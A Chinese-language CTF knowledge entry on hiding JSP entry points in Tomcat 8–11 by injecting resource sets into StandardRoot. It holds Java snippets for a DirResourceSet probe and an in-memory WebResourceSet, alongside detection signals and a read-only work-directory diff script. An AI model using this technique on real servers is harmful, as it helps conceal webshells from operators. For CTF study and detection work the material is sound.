---
title: CTF Web - Tomcat 资源层注入
categories: ["web"]
topics:
  - Tomcat WebResourceRoot
  - WebResourceSet
  - JSP 虚拟资源
  - 内存马
  - Jasper
signals:
  - 请求的 JSP 在 webapp 目录下不存在但能返回 200
  - work 目录出现 org.apache.jsp 包下的新编译类
  - StandardRoot 的 preResources 列表多出未知项
  - context.xml 未被修改但 JSP 可访问
  - JspServlet 编译日志出现不存在的 JSP 路径
  - JMX 中 WebResourceRoot 的 baseUrls 与部署包不一致
  - 删除磁盘 JSP 后页面仍可访问
load_when: 在 Tomcat 8/9/10/11 中遇到磁盘上没有对应 JSP、但请求仍被 Jasper 编译执行的情况，需要检查 WebResourceRoot 的资源集合与 work 目录编译产物时加载。
---

# CTF Web - Tomcat 资源层注入

> **适用版本**：Tomcat 8.0–11（`WebResourceRoot`/`StandardRoot` 自 8.0 引入），Jasper 随容器版本；Tomcat 7 及更早使用 `DirContext` 体系，不适用本文 API，版本细节以版本窗口为准。
> **最后更新**：2026-12-14
> **覆盖**：`StandardRoot` 的 pre/main/jar/post 四段资源搜索顺序、`addPreResources`/`addJarResources`/`addPostResources`/`createWebResourceSet` 的调用面、`DirResourceSet`/`JarResourceSet`/自定义 `WebResourceSet` 三种落点，以及 Jasper 编译虚拟 JSP 的完整链路与 work 目录残留。
> **参考**：Tomcat 10.1 `WebResourceRoot`/`WebResourceSet`/`StandardRoot` Javadoc、Jasper How-To 与 Context 配置文档，完整链接见文末。
> **边界**：与 `knowledge/web-java-memory-shell.md` 的分工：该文覆盖 Filter/Servlet/Listener/Valve 等组件注册型内存马，本文只讲「不新增容器组件、改资源解析结果」的资源层路径。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

1. **请求 `/shell.jsp` 返回 200 且内容随参数变化，但 `find webapps -name 'shell.jsp'` 为空** → 资源不是从磁盘 webapp 读出来的，优先怀疑 `WebResourceRoot` 被替换或追加了资源集。
2. **`work/Catalina/localhost/<app>/org/apache/jsp/` 下出现新的 `*_jsp.java`/`*_jsp.class`，而源 JSP 找不到** → Jasper 编译过一份「虚拟 JSP」，编译产物是资源层注入最稳定的残留证据。
3. **`catalina.out` 出现 `JspServlet` 编译日志，路径指向一个磁盘上不存在的文件** → Jasper 通过 `ServletContext.getResource` 拿到了资源，而该资源由 `WebResourceRoot` 提供。
4. **通过 JMX 查看 `Catalina:type=WebResourceRoot,host=*,context=*`，`preResources` 或 `postResources` 列表长度异常** → 正常部署通常只有 main 与 jar 资源，多出来的 pre/post 项是注入点。
5. **`StandardContext` 的 `resources` 字段实现类不是预期的 `StandardRoot`，而是匿名子类或自定义类** → 攻击者可能整体替换了资源根，需对比类名与字段。
6. **`context.xml`、`server.xml`、`web.xml` 的 mtime 与部署时间一致，但应用行为已变** → 配置未被改，变化发生在运行期对象图里，属于内存驻留而非磁盘持久化。
7. **删除 webapp 下的 JSP 后页面仍能访问，重启 Tomcat 后失效** → 资源来自运行期注册的资源集，重启即消失，符合资源层注入的生命周期。
8. **`DefaultServlet` 对某个静态路径返回的 `Content-Length`/`Last-Modified` 与磁盘文件不一致** → 资源集里存在同名覆盖项，`getResource` 命中了更高优先级的 pre 资源。
9. **`JspRuntimeContext` 的 `jsps` map 中出现未在部署清单里的 JSP 路径** → Jasper 已经为虚拟资源建立编译上下文，可据此反查注册来源。
10. **`/manager/text/list` 显示应用正常，但 `WebResourceRoot.getBaseUrls()` 多出未知目录或 JAR URL** → 资源根被追加了外部 base，需进一步确认是运维挂载还是攻击者注入。

> **残留证据/检测点**：`work` 目录的 `org.apache.jsp.*` 编译类、`StandardRoot.preResources` 列表、Jasper 编译日志中的虚拟路径，三者互相印证；只有页面现象而没有这三类证据时，先排查反向代理缓存。

## 核心知识点

### StandardRoot 的五段资源结构

Tomcat 8.0 起用 `WebResourceRoot` 取代旧的 `DirContext`，`StandardRoot` 是默认实现。它把 webapp 的资源拆成五段：`preResources`、`mainResources`、`classResources`、`jarResources`、`postResources`，`getResource(path)` 按 **pre → main → class → jar → post** 的顺序查找，第一个命中的资源胜出。`mainResources` 对应 webapp 根目录，`classResources` 对应 `WEB-INF/classes`，`jarResources` 对应 `WEB-INF/lib` 下的 JAR，pre/post 默认不存在，是留给框架与运维扩展的挂载点。

这个设计本意是让框架可以在不修改 webapp 目录的情况下提供资源，例如把静态资源放到外部目录、把 JSP 打到 JAR 里。攻击者利用的正是同一套扩展点：只要能拿到 `StandardContext`，调用 `getResources().addPreResources(...)` 就能让一个外部目录或自定义资源集优先于真实 webapp 被命中。由于不涉及 `FilterDef`、`ServletDef`、`Listener` 等组件注册，常规的「组件表对账」查不到新增项。

### WebResourceRoot 与 WebResourceSet 的关键方法

`WebResourceRoot` 接口的核心是 `getResource(String path)`、`getResources(String path)`、`getResourcePaths(String path)`、`list(String path)`，以及三组扩展方法：`addPreResources(WebResourceSet)`、`addJarResources(WebResourceSet)`、`addPostResources(WebResourceSet)`；还有 `createWebResourceSet(ResourceSetType type, String webAppMount, String base, String internalPath)` 与接收 `URL` 的重载。读取侧提供 `getPreResources()`、`getJarResources()`、`getPostResources()`、`getBaseUrls()`。

需要特别注意：这个接口**没有 `removeResources`**。资源一旦加入，标准 API 无法单独摘除；要恢复只能重建 `StandardRoot`、替换整个 `resources` 对象，或重启容器。CTF 中这意味着「注入容易、清理难」，蓝队排查时也应把「pre/post 列表只增不减」当作可疑特征。`WebResourceSet` 是抽象类，子类必须实现 `getResource`、`getResourcePaths`、`getInputStream`、`getURL`、`getBaseUrl`、`getMount` 等一整套方法；自定义内存资源集的工作量主要在这里。

### 三种落点：DirResourceSet、JarResourceSet 与自定义资源集

`DirResourceSet(WebResourceRoot root, String webAppMount, String base, String internalPath)` 把磁盘目录挂到某个 URL 前缀，最省事，但资源仍在磁盘，属于「磁盘辅助」而非纯内存。`JarResourceSet(WebResourceRoot root, String webAppMount, URL base, String internalPath, String jarFile)` 把 JAR 内条目挂出来，JSP 源码可以藏在 JAR 里，磁盘上只有一个 JAR 文件。

真正接近「无文件」的是自定义 `WebResourceSet`/`WebResource`：在 `getResource(path)` 里对目标路径返回一个 `WebResource` 实现，`getInputStream()` 返回内存中的 JSP 字节，`getLastModified()`/`getContentLength()` 返回稳定值。这样 webapp 目录与 work 目录之外都没有源文件，但 Jasper 仍会把 JSP 编译成 Java 与 class 落到 work 目录——编译产物是这条路线的天然破绽。

### Jasper 如何消费虚拟资源

请求进入 `JspServlet` 后，Jasper 通过 `ServletContext.getResource(path)` 获取 JSP 源；`ServletContext` 的实现最终委托给 `StandardContext.getResources().getResource(path)`。因此只要 `WebResourceRoot` 返回了内容，Jasper 并不关心它来自磁盘、JAR 还是内存。随后 `JspCompilationContext` 生成 servlet 源码，`JspServlet` 调用编译器把源码写到 `work` 目录并编译加载。

这条链上有三个可控点：资源内容（返回什么 JSP）、资源元数据（`getLastModified` 影响是否重编译）、以及 `work` 目录位置（`StandardContext.getWorkPath()`）。攻击者常把 `getLastModified` 固定为较早时间，避免每次请求都触发重编译；防守方则可以用「work 目录出现新 `org.apache.jsp` 类」作为高置信检测点。

### 为什么资源层比组件注册更隐蔽

Filter/Servlet/Listener 型内存马会在 `StandardContext` 的 `filterConfigs`、`children`、`applicationLifecycleListeners` 等结构里留下新对象，JMX、Arthas、heap dump 都容易对账。资源层注入只改 `resources` 的列表，容器组件数量不变，`/manager` 的应用列表也不变；如果只查「有没有新 Servlet/Filter」，会完全漏掉。

但资源层注入的约束更强：必须有 JSP 引擎（或目标资源恰好被 `DefaultServlet` 直接返回）、必须能让 `StandardContext` 重新解析资源（部分版本有缓存）、必须处理 Jasper 的编译与类加载。它更适合作为「拿到一次执行原语后，把 JSP 入口藏起来」的二级手法，而不是单独作为初始入口。

**残留证据/检测点**：`StandardRoot` 的 `preResources`/`postResources` 列表、`work` 目录新增的 `org.apache.jsp` 类、`JspRuntimeContext.jsps` 中的虚拟路径；三者中任意两项同时出现即可高度确认。

### 时效性：当前版本窗口与失效分层

| 技术 | 引入版本 | 生效条件 | 2025–2026 现状 |
| --- | --- | --- | --- |
| `WebResourceRoot`/`StandardRoot` | Tomcat 8.0 | 使用默认资源根 | 可用；Tomcat 8.5/9/10/11 均保留 |
| `addPreResources`/`addPostResources` | Tomcat 8.0 | 能取得 `StandardContext` | 可用；接口稳定，无移除迹象 |
| `createWebResourceSet` | Tomcat 8.0 | 指定 `ResourceSetType` 与 base | 可用；PRE/JAR/POST 三种类型 |
| `DirResourceSet` 挂外部目录 | Tomcat 8.0 | 目录对 Tomcat 进程可读 | 可用；但资源落盘，隐蔽性一般 |
| `JarResourceSet` 挂 JAR | Tomcat 8.0 | JAR URL 可读 | 可用；适合把 JSP 源藏进 JAR |
| 自定义内存 `WebResourceSet` | Tomcat 8.0 | 能编译并加载自定义类 | 可用；实现量大，依赖当前接口版本 |
| Tomcat 7 `DirContext` 体系 | Tomcat 7 及更早 | 旧 API | 已失效；`WebResourceRoot` 不存在，需换用 `DirContext` 思路 |
| 运行期移除单个资源集 | 无 | — | 不可用；接口无 `removeResources`，只能整体替换或重启 |

## 攻击链与解题流程

### Step 1：确认 Tomcat 版本与资源根实现

**目的**：确认目标使用 `WebResourceRoot` 体系而非 Tomcat 7 的 `DirContext`，并定位 `StandardContext` 的获取路径。

**命令**：

```bash
# 版本与部署信息
curl -sS -I http://target/ | grep -i '^server'
curl -sS http://target/manager/text/list -u user:pass

# 容器内确认
ps -ef | grep -i '[c]atalina'
jcmd <pid> VM.system_properties | grep -E 'catalina\.(base|home)|java.version'
```

**失败分支**：`Server` 头被抹掉、`/manager` 403 时，改从错误页、`WEB-INF/web.xml` 泄露、`actuator/info` 推断版本；若确认是 Tomcat 7，`WebResourceRoot` 不存在，转 `DirContext` 或传统组件型内存马。

### Step 2：建立资源与编译基线

**目的**：记录当前 `preResources`/`postResources` 与 work 目录状态，后续才能证明「多出来的资源集」和「新编译类」是攻击者加的。

**命令**：

```bash
# work 目录基线（路径随应用名变化）
find "$CATALINA_BASE/work" -type f \( -name '*_jsp.java' -o -name '*_jsp.class' \) \
  | sort > /tmp/jsp.before.txt
wc -l /tmp/jsp.before.txt

# 通过 JMX 读资源根（本机 JMX 端口需开启）
jcmd <pid> ManagementAgent.status || true
```

```text
-- Arthas 只读查看 StandardContext.resources 的实现类与 pre/post 列表
vmtool --action getInstances --className org.apache.catalina.core.StandardContext \
  --express 'instances[0].resources.getClass().getName()'
```

**失败分支**：JMX 未开、Arthas 不能 attach 时，退回 heap dump 里搜 `StandardRoot` 对象；若连 heap dump 都拿不到，只能依赖 work 目录与访问日志做黑盒判断。

### Step 3：注册一个探针资源集

**目的**：用最小化的 `DirResourceSet` 验证「资源层可以覆盖 JSP 路径」，探针 JSP 只输出固定字符串，不写任何业务逻辑。

**命令**：

```java
// 示意：ctx 为当前 StandardContext，dir 为 Tomcat 进程可读的探针目录
org.apache.catalina.WebResourceRoot root = ctx.getResources();
org.apache.catalina.webresources.DirResourceSet probe =
        new org.apache.catalina.webresources.DirResourceSet(
                root, "/probe", "/tmp/probe-web", "/");
root.addPreResources(probe);
```

```bash
# 探针目录里只放一个打印固定标记的 JSP
mkdir -p /tmp/probe-web
printf '<%% out.println("RESOURCE-PROBE-OK"); %%>' > /tmp/probe-web/probe.jsp
curl -sS http://target/probe/probe.jsp
```

**失败分支**：访问 404，说明 `webAppMount` 与实际 URL 不匹配或 `JspServlet` 未映射 `*.jsp`；访问 500，查看 `catalina.out` 的 Jasper 编译错误，常见原因是探针 JSP 语法或依赖缺失；抛 `IllegalArgumentException`，检查 base 目录是否存在、`internalPath` 是否以 `/` 开头。

### Step 4：改为内存资源集并触发编译

**目的**：去掉磁盘上的 JSP 源文件，验证 Jasper 仍能通过自定义 `WebResourceSet` 编译并执行内存中的 JSP。

**命令**：

```java
// 示意：只实现最小方法集，getResource 命中目标路径时返回内存 WebResource
public final class MemResourceSet extends org.apache.catalina.WebResourceSet {
    private final byte[] jsp;
    public MemResourceSet(WebResourceRoot root, String mount, byte[] jsp) {
        super(root, mount, null, "/");
        this.jsp = jsp;
    }
    @Override public org.apache.catalina.WebResource getResource(String path) {
        if (!"/mem.jsp".equals(path)) return null;
        return new org.apache.catalina.WebResource() {
            public String getPath() { return path; }
            public String getWebappPath() { return path; }
            public boolean isDirectory() { return false; }
            public boolean isFile() { return true; }
            public boolean isVirtual() { return true; }
            public long getLastModified() { return 1700000000000L; }
            public long getContentLength() { return jsp.length; }
            public java.io.InputStream getInputStream() {
                return new java.io.ByteArrayInputStream(jsp);
            }
            // 其余只读方法按接口返回 null/false/空数组，代码从略
        };
    }
    // getResourcePaths/getInputStream/getURL 等方法按接口实现，代码从略
}
```

```bash
# 注册后请求，观察是否生成 work 编译产物
curl -sS http://target/mem.jsp
find "$CATALINA_BASE/work" -type f -name '*mem_jsp*' -ls
```

**失败分支**：`AbstractMethodError`/`ClassFormatError`，说明自定义类是按旧版 Tomcat 接口编译的，需用目标版本 API 重编译；Jasper 报 `getResource` 返回 null，检查 `webAppMount` 与 `getResource` 的 path 参数是否带前导斜杠；编译成功但 404，检查 `JspServlet` 的 mapping 是否覆盖该扩展名。

### Step 5：驻留核查与清理边界

**目的**：确认资源集在多次请求后仍生效，并明确「无法单独移除」的清理边界，避免误以为删除探针文件就恢复了。

**命令**：

```bash
# 连续请求与 work 对账
for i in 1 2 3; do curl -sS -o /dev/null -w '%{http_code}\n' http://target/mem.jsp; done
find "$CATALINA_BASE/work" -type f -name '*_jsp.class' | sort > /tmp/jsp.after.txt
diff /tmp/jsp.before.txt /tmp/jsp.after.txt || true
```

```text
-- 确认资源集仍在：Arthas 只读查看 preResources 数量
vmtool --action getInstances --className org.apache.catalina.webresources.StandardRoot \
  --express 'instances[0].getPreResources().length'
```

```python
# 只读：对比 work 目录前后快照，列出新增的 JSP 编译类
import sys

def load(path):
    with open(path, encoding="utf-8", errors="ignore") as fh:
        return {line.strip() for line in fh if line.strip()}

before, after = load(sys.argv[1]), load(sys.argv[2])
for item in sorted(after - before):
    print("NEW", item)
```

**失败分支**：资源集数量为 0，说明容器重建过 `StandardRoot` 或应用已重载；work 目录没有新增类，可能是 Jasper 复用了旧编译结果，检查 `getLastModified` 是否恒定导致未重编译。清理只能替换 `resources` 或重启，不要尝试在标准 API 里找 `removeResources`。

## 常见变体与绕过

1. **`addPreResources` + `DirResourceSet`**：最小实现，外部目录优先于 webapp；资源落盘，适合 CTF 快速验证。
2. **`addPostResources` + `DirResourceSet`**：优先级最低，只有 main/jar 都未命中时才生效；适合覆盖不存在路径，不会影响真实文件。
3. **`addJarResources` + `JarResourceSet`**：JSP 源藏进 JAR，磁盘只多一个 JAR；JAR 可放在临时目录并在重启后消失。
4. **`createWebResourceSet(ResourceSetType.PRE, ...)`**：用工厂方法创建资源集，少写构造器参数；适合在脚本里按类型批量注册。
5. **自定义 `WebResourceSet` 返回内存 JSP**：源文件不落盘，只有 work 编译产物；实现量大，需匹配目标 Tomcat 的抽象方法。
6. **整体替换 `StandardContext.resources`**：用自定义 `WebResourceRoot` 代理原对象，在 `getResource` 里做路径劫持；隐蔽性更高，但容易破坏静态资源加载。
7. **`JspServlet` 映射扩展名滥用**：把 `*.jspx`、`*.tag` 等映射也纳入，绕过只监控 `*.jsp` 的规则；需确认 Jasper 实际支持的后缀。
8. **`DefaultServlet` 静态资源覆盖**：不经过 Jasper，直接把内存资源作为静态文件返回；没有编译产物，但只能返回固定内容，不能执行代码。
9. **嵌入式 Tomcat 的 `Tomcat.addWebapp` 自定义 Context**：在 Spring Boot 中通过 `TomcatServletWebServerFactory` 定制 `Context`，把资源集注册进内嵌容器；重启后失效。
10. **Tomcat 7 `DirContext` 替代路径**：旧版本没有 `WebResourceRoot`，改用 `DirContext`/`FileDirContext` 挂载；API 完全不同，不能照搬本文代码。

## 工具与脚本模板

| 工具/模板 | 用途 | 读写属性 | 关键点 |
| --- | --- | --- | --- |
| Tomcat Javadoc | 查 `WebResourceRoot` 方法签名 | 只读 | 以目标版本文档为准，不要跨版本套用 |
| `jcmd VM.system_properties` | 定位 `catalina.base` | 只读 | 确认 work/webapps 实际路径 |
| JMX `WebResourceRoot` MBean | 看 pre/post 列表 | 只读 | 需开启 JMX 远程端口 |
| Arthas `vmtool` | 按类型取 `StandardContext` | 只读 | `getInstances` 需先加载类 |
| Eclipse MAT | heap 中查 `StandardRoot` | 只读 | OQL 查 `preResources` 字段 |
| `find work -name '*_jsp*'` | 编译产物对账 | 只读 | 前后快照 diff 最有效 |
| `catalina.out` | Jasper 编译日志 | 只读 | 关注虚拟路径与编译失败栈 |
| `curl` | 黑盒验证资源可达 | 只读 | 记录状态码、长度、Last-Modified |
| `jar tf` | 检查可疑 JAR 条目 | 只读 | 找 `*.jsp`/`*.class` 异常条目 |
| `javap -p` | 校验自定义资源集类 | 只读 | 确认接口方法齐全 |
| 下方 Python 脚本 | work 快照差分 | 只读 | 输出新增编译类清单 |

```python
#!/usr/bin/env python3
# 只读脚本：对比两次 work 目录快照，列出新增/删除的 JSP 编译产物。
# 用法：python3 work_diff.py before.txt after.txt
import sys

def load(path: str) -> set[str]:
    with open(path, encoding="utf-8", errors="ignore") as fh:
        return {line.strip() for line in fh if line.strip()}

def main(before: str, after: str) -> int:
    old, new = load(before), load(after)
    for item in sorted(new - old):
        print(f"NEW   {item}")
    for item in sorted(old - new):
        print(f"GONE  {item}")
    print(f"summary: +{len(new - old)} -{len(old - new)}")
    return 0

if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1], sys.argv[2]))
```

**残留证据/检测点**：`work` 目录新增的 `org.apache.jsp` 编译类、JMX 中 `preResources` 列表长度、Jasper 日志里的虚拟 JSP 路径，是资源层注入的三条独立证据。

## 易错点与验证

| 现象 | 常见误判 | 验证方法 | 结论 |
| --- | --- | --- | --- |
| 访问虚拟 JSP 返回 404 | 认为资源集没注册成功 | 检查 `webAppMount` 与 URL 前缀是否一致 | 挂载点写错是最常见原因 |
| 资源集列表为空 | 认为注入失败 | 确认拿到的是当前 Context 而非父 Context | 多应用部署时容易操作错 Context |
| work 目录没有编译类 | 认为 Jasper 没执行 | 查 `getLastModified` 是否恒定、是否命中缓存 | 恒定时间戳会阻止重编译 |
| 删除 JSP 文件后仍可访问 | 认为有磁盘残留 | 查 `preResources` 与 JAR 条目 | 资源可能来自 pre 资源集，不是原文件 |
| 重启后页面消失 | 认为漏洞被修复 | 检查启动脚本与部署包是否仍有入口 | 资源层注入本身不持久，重启清除属正常 |
| 自定义资源集抛 `AbstractMethodError` | 认为 Tomcat 不支持 | 用目标版本 Javadoc 对照抽象方法 | 跨版本编译是最常见根因 |
| JMX 看不到 WebResourceRoot | 认为没有注入 | 查 MBean 命名与权限，或改用 heap dump | MBean 未注册不等于对象不存在 |
| `postResources` 覆盖不生效 | 认为接口坏了 | 确认 main/jar 是否已命中同名路径 | post 优先级最低，只对未命中路径生效 |

## 进阶方向

1. **资源集与类加载器的联动**：`WebResourceSet.getClassLoader()` 可返回自定义 loader，研究 Jasper 编译时如何选择 loader，可发现新的类加载劫持面。
2. **`JspRuntimeContext` 缓存投毒**：已编译 JSP 的 `JspServletWrapper` 缓存在 `jsps` map，研究缓存键与 `getLastModified` 的关系，可减少重复编译痕迹。
3. **Tomcat 11 的虚拟线程与资源锁**：高并发下 `StandardRoot` 的缓存锁行为变化，可能影响资源集注入的稳定性与检测窗口。
4. **在野检测规则**：把 `preResources` 数量、work 目录新增类、Jasper 日志虚拟路径做成三条独立规则，评估误报率。
5. **与 RASP 的对抗**：RASP 若只插桩 `Filter`/`Servlet` 注册点，资源层注入可能完全绕过；验证 RASP 是否覆盖 `WebResourceRoot`。
6. **容器外挂载的合法场景**：Kubernetes ConfigMap、Spring Boot 静态资源外置都会用 pre/post 资源，检测时需先排除运维配置。

## 参考来源

1. [Tomcat 10.1 - WebResourceRoot Javadoc](https://tomcat.apache.org/tomcat-10.1-doc/api/org/apache/catalina/WebResourceRoot.html)（访问于 2026-12-14）
2. [Tomcat 10.1 - WebResourceSet Javadoc](https://tomcat.apache.org/tomcat-10.1-doc/api/org/apache/catalina/WebResourceSet.html)（访问于 2026-12-14）
3. [Tomcat 10.1 - StandardRoot Javadoc](https://tomcat.apache.org/tomcat-10.1-doc/api/org/apache/catalina/webresources/StandardRoot.html)（访问于 2026-12-14）
4. [Tomcat 10.1 - DirResourceSet Javadoc](https://tomcat.apache.org/tomcat-10.1-doc/api/org/apache/catalina/webresources/DirResourceSet.html)（访问于 2026-12-14）
5. [Tomcat 10.1 - JarResourceSet Javadoc](https://tomcat.apache.org/tomcat-10.1-doc/api/org/apache/catalina/webresources/JarResourceSet.html)（访问于 2026-12-14）
6. [Tomcat 10.1 - Jasper How-To](https://tomcat.apache.org/tomcat-10.1-doc/jasper-howto.html)（访问于 2026-12-14）
7. [Tomcat 10.1 - Context Configuration](https://tomcat.apache.org/tomcat-10.1-doc/config/context.html)（访问于 2026-12-14）
8. [Tomcat 10.1 - JspServlet Javadoc](https://tomcat.apache.org/tomcat-10.1-doc/api/org/apache/jasper/servlet/JspServlet.html)（访问于 2026-12-14）
